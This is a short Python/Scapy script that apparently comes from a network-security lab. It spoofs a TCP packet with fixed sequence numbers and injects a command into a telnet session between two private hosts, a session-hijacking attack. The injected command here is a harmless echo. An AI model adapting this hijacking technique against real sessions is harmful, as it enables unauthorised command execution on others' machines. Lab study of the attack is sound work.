#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.5", dst="10.9.0.6")
tcp = TCP(sport=45616, dport=23, flags="A", seq=2384701667, ack=3636944062)
data = "echo ola\r\n"
pkt = ip/tcp/data
ls(pkt)
send(pkt, verbose=0)
